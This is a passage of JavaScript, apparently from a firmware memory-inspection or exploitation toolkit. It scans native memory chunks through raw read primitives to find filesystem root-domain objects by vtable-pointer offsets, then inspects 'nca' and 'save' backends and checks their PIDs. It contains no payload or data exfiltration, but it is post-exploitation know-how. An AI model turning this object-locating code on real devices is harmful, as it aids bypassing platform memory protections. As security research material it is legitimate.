    for (var offset = 0; offset + 0x20 <= config.ROOT_CAPTURE_CHUNK;
        offset += 8) {
        var candidateAddress = chunkAddress + offset;
        var candidateFirst = read64(buffer + BigInt(offset));
        var candidateSecond = read64(buffer + BigInt(offset + 8));
        var candidateManager = read64(buffer + BigInt(offset + 0x18));
        var candidate = recordRootDomainCandidate(candidateAddress,
                                                  candidateFirst, candidateSecond, candidateManager);

        if (candidate) {
            var key = candidate.address.toString(16) + ":" +
                candidate.rootVptr.toString(16) + ":" +
                candidate.manager.toString(16);

            if (!seen[key]) {
                seen[key] = true;
                candidates.push(candidate);
            }
        }
    }

    if (carry && carry.bytes.length === 0x18) {
        var boundary = carry.bytes.slice();
        for (var byteIndex = 0; byteIndex < 0x18; byteIndex++) {
            boundary.push(Number(read8(buffer + BigInt(byteIndex))));
        }
        for (var boundaryOffset = 0; boundaryOffset < 0x18;
            boundaryOffset += 8) {
            var boundaryAddress = carry.address + boundaryOffset;
            var boundaryFirst = AnalysisBytes.readU64LE(boundary, boundaryOffset);
            var boundarySecond = AnalysisBytes.readU64LE(boundary,
                                                         boundaryOffset + 8);
            var boundaryManager = AnalysisBytes.readU64LE(boundary,
                                                          boundaryOffset + 0x18);
            var boundaryCandidate = recordRootDomainCandidate(boundaryAddress,
                                                              boundaryFirst, boundarySecond, boundaryManager);

            if (boundaryCandidate) {
                var boundaryKey = boundaryCandidate.address.toString(16) + ":" +
                    boundaryCandidate.rootVptr.toString(16) + ":" +
                    boundaryCandidate.manager.toString(16);

                if (!seen[boundaryKey]) {
                    seen[boundaryKey] = true;
                    candidates.push(boundaryCandidate);
                }
            }
        }
    }

    return {candidates, seen};
}


/**
 * The same pass, filtered. The retained owner layout folds into the wrapper scan
 * because owner starts are a subset of the wrapper range, and walking the chunk
 * twice for both shapes would double the read cost of the capture.
 */
export function scanRootDomainChunkPrefiltered(input) {
    const config = input.config;
    const buffer = input.buffer;
    const chunkAddress = input.chunkAddress;
    const carry = input.carry;
    const candidates = input.candidates.slice();
    const seen = {...input.seen};
    const chunkLength = config.ROOT_CAPTURE_CHUNK;
    /*
     * The owner check reads the word at +0x20 and the domain filter reads the word at
     * +0x00. Four iterations apart, the first read is the second: a four-slot ring
     * keeps the last four owner words so every qword is read once instead of twice.
     * The reuse holds only where the owner bound allowed that read, hence the two
     * edges. Below +0x20 no owner word exists yet; past chunkLength - 0x58 the +0x20
     * read fell out of the chunk and never happened, so the slot was left stale.
     */
    const ringStart = 0x20;
    const ringEnd = chunkLength - 0x58;
    var ring = [0n, 0n, 0n, 0n];
    var reads = 0;
    var offsetAddress = 0n;

    for (var offset = 0; offset + 0x20 <= chunkLength;
        offset += 8, offsetAddress += 8n) {
        var candidateAddress = chunkAddress + offset;
        var candidatePointer = buffer + offsetAddress;
        var ringSlot = (offset >>> 3) & 3;
        var candidateFirst;

        if (offset >= ringStart && offset <= ringEnd) {
            candidateFirst = ring[ringSlot];
        } else {
            candidateFirst = read64(candidatePointer);
            reads++;
        }

        /*
         * The owner layout guards more strictly than a plain domain wrapper, so its
         * scan folds into this aligned pass instead of walking every word twice.
         * Owner starts are a subset of the wrapper scan range.
         */
        if (offset + 0x78 <= chunkLength) {
            var ownerWord = read64(candidatePointer + 0x20n);
            reads++;
            ring[ringSlot] = ownerWord;

            if (isRetainedOwnerAtPointer(candidatePointer, input, ownerWord)) {
                input.rememberRetainedOwner(candidateAddress,
                                            input.copyNativeBytes(candidatePointer, 0x78), 0);
            }
        }

        var candidateSecond = undefined; // Fresh value for this slot.

        /*
         * A domain candidate needs a canonical first word. The second word is only
         * fetched when that condition holds or when a cache-array header matches,
         * so both searches still run to completion.
         */
        if (input.scanRetainedArrays && offset + 0x5A0 <=
                config.ROOT_CAPTURE_CHUNK &&
            candidateFirst === input.retainedHeader0) {
            candidateSecond = read64(candidatePointer + 8n);

            if (isRetainedArrayAtPointer(candidateSecond, candidatePointer,
                                         input)) {
                input.rememberRetainedArray(candidateAddress,
                                            input.copyNativeBytes(candidatePointer, 0x5A0), 0);
            }
        }

        if (candidateFirst < 0x28E0n ||
            !RootLayout.isCanonicalPointer(candidateFirst)) {
            continue;
        }

        if (candidateSecond === undefined) {
            candidateSecond = read64(candidatePointer + 8n);
        }

        if (candidateSecond - candidateFirst !== 0x58n) {
            continue;
        }

        var vptrPairRoot = candidateFirst - 0x28E0n;

        if (!RootLayout.isCanonicalPointer(candidateSecond) ||
            !RootLayout.isCanonicalPointer(vptrPairRoot) ||
            vptrPairRoot + 0x5880n >= 0x8000000000n) {
            continue;
        }

        var candidateManager = read64(candidatePointer + 0x18n);
        var candidate = recordRootDomainCandidate(candidateAddress,
                                                  candidateFirst, candidateSecond, candidateManager);

        if (candidate) {
            var key = candidate.address.toString(16) + ":" +
                candidate.rootVptr.toString(16) + ":" +
                candidate.manager.toString(16);

            if (!seen[key]) {
                seen[key] = true;
                candidates.push(candidate);
            }
        }
    }

    if (carry && carry.bytes.length === 0x18) {
        var boundary = carry.bytes.concat(input.copyNativeBytes(buffer, 0x18));
        for (var boundaryOffset = 0; boundaryOffset < 0x18;
            boundaryOffset += 8) {
            var boundaryAddress = carry.address + boundaryOffset;
            var boundaryFirst = AnalysisBytes.readU64LE(boundary, boundaryOffset);
            var boundarySecond = AnalysisBytes.readU64LE(boundary,
                                                         boundaryOffset + 8);

            if (boundarySecond - boundaryFirst !== 0x58n ||
                boundaryFirst < 0x28E0n) {
                continue;
            }

            var boundaryRootVptr = boundaryFirst - 0x28E0n;

            if (!RootLayout.isCanonicalPointer(boundaryFirst) ||
                !RootLayout.isCanonicalPointer(boundarySecond) ||
                !RootLayout.isCanonicalPointer(boundaryRootVptr) ||
                boundaryRootVptr + 0x5880n >= 0x8000000000n) {
                continue;
            }

            var boundaryManager = AnalysisBytes.readU64LE(boundary,
                                                          boundaryOffset + 0x18);
            var boundaryCandidate = recordRootDomainCandidate(boundaryAddress,
                                                              boundaryFirst, boundarySecond, boundaryManager);

            if (boundaryCandidate) {
                var boundaryKey = boundaryCandidate.address.toString(16) + ":" +
                    boundaryCandidate.rootVptr.toString(16) + ":" +
                    boundaryCandidate.manager.toString(16);

                if (!seen[boundaryKey]) {
                    seen[boundaryKey] = true;
                    candidates.push(boundaryCandidate);
                }
            }
        }
    }

    return {candidates, seen, reads};
}

/** Copy the last 0x18 bytes of a capture chunk, which carry the domain tail. */
export function captureDomainTail(input) {
    const config = input.config;
    const buffer = input.buffer;
    const chunkAddress = input.chunkAddress;
    var bytes = input.copyNativeBytes(buffer + BigInt(config.ROOT_CAPTURE_CHUNK - 0x18), 0x18);
    return {address: chunkAddress + config.ROOT_CAPTURE_CHUNK - 0x18,
        bytes: bytes};
}

/** Build one domain candidate and drop it when its root vptr falls outside user space. */
export function recordRootDomainCandidate(address, first, second, manager) {
    var candidate = RootLayout.makeDomainCandidate(address, first, second,
                                                   manager, {domainVptrDelta: 0x58n, rootVptrDelta: 0x28E0n});

    if (!candidate || BigInt(candidate.rootVptr) + 0x5880n >= 0x8000000000n) {
        return null;
    }

    return candidate;
}

// ----- Root backend inspection -----

/*
 * The reference fs-root-pid implementation follows each root pointer and checks
 * raw == control + 0x18, a canonical backend vptr, and PID == root PID or 1. It has
 * no firmware-specific NCA or save vtable constant, so this guard records the vptr
 * shape and never claims a concrete class identity.
 */
export async function inspectRootBackend(name, raw, control, pidOffset, rootPid,
                                         outputBuf, input) {
    var expectedPidOffset = -1;

    if (name === "nca") {
        expectedPidOffset = 0x20;
    } else if (name === "save") {
        expectedPidOffset = 0x28;
    }

    var linksOk = expectedPidOffset === pidOffset &&
        RootLayout.isCanonicalPointer(raw) && RootLayout.isCanonicalPointer(control) &&
        raw === control + 0x18n;

    if (!linksOk) {
        return {name: name, read: false, linksOk: false,
            vptrShapeOk: false, pidOk: false, stable: false};
    }

    var backendAddress = Number(raw);
    var backendRead = await readFsAddressBytes({...input,
        address: backendAddress, length: 0x60, outputBuf});

    if (!backendRead.ok) {
        return {name: name, read: false, linksOk: true,
            vptrShapeOk: false, pidOk: false, stable: false};
    }

    var vptr = AnalysisBytes.readU64LE(backendRead.bytes, 0);
    var vptrShapeOk = RootLayout.isCanonicalPointer(vptr);

    if (!vptrShapeOk) {
        return {name: name, read: true, linksOk: true,
            vptrShapeOk: false, pidOk: false, stable: false};
    }

    var pid = AnalysisBytes.readU64LE(backendRead.bytes, pidOffset);
    var pidPlausible = pid > 0n && pid < 0x1000000n;
    var pidMatchesRootOrOne = pid === rootPid || pid === 1n;
    var pidOk = pidPlausible && pidMatchesRootOrOne;
    var reread = await readFsAddressBytes({...input,
        address: backendAddress, length: 0x60, outputBuf});
    var stable = reread.ok && AnalysisBytes.equal(reread.bytes,
                                                  backendRead.bytes);
    return {name: name, address: backendAddress, read: true,
        linksOk: linksOk, vptrShapeOk: vptrShapeOk, pidOk: pidOk,
        stable: stable, vptr: vptr, pid: pid,
        bytes: backendRead.bytes.slice()};
}

/* The caller guards the chunk bound, so the word at +0x20 arrives already read. */
function isRetainedOwnerAtPointer(candidatePointer, input, ownerWord) {
    return ownerWord === input.retainedOwnerSize &&
        read64(candidatePointer + 0x28n) === 0x4000n &&
        read64(candidatePointer + 0x50n) === 0x5A0n &&
        Number(read32(candidatePointer + 0x58n)) === 10 &&
        read64(candidatePointer + 0x60n) === 14n;
}

function isRetainedArrayAtPointer(candidateSecond, candidatePointer, input) {
    return candidateSecond === input.retainedHeader1 &&
        Number(read8(candidatePointer + 0x10n)) === 0 &&
        read64(candidatePointer + 0x18n) === 0n &&
        read64(candidatePointer + 0x20n) === 0n &&
        read64(candidatePointer + 0x28n) === 0n;
}
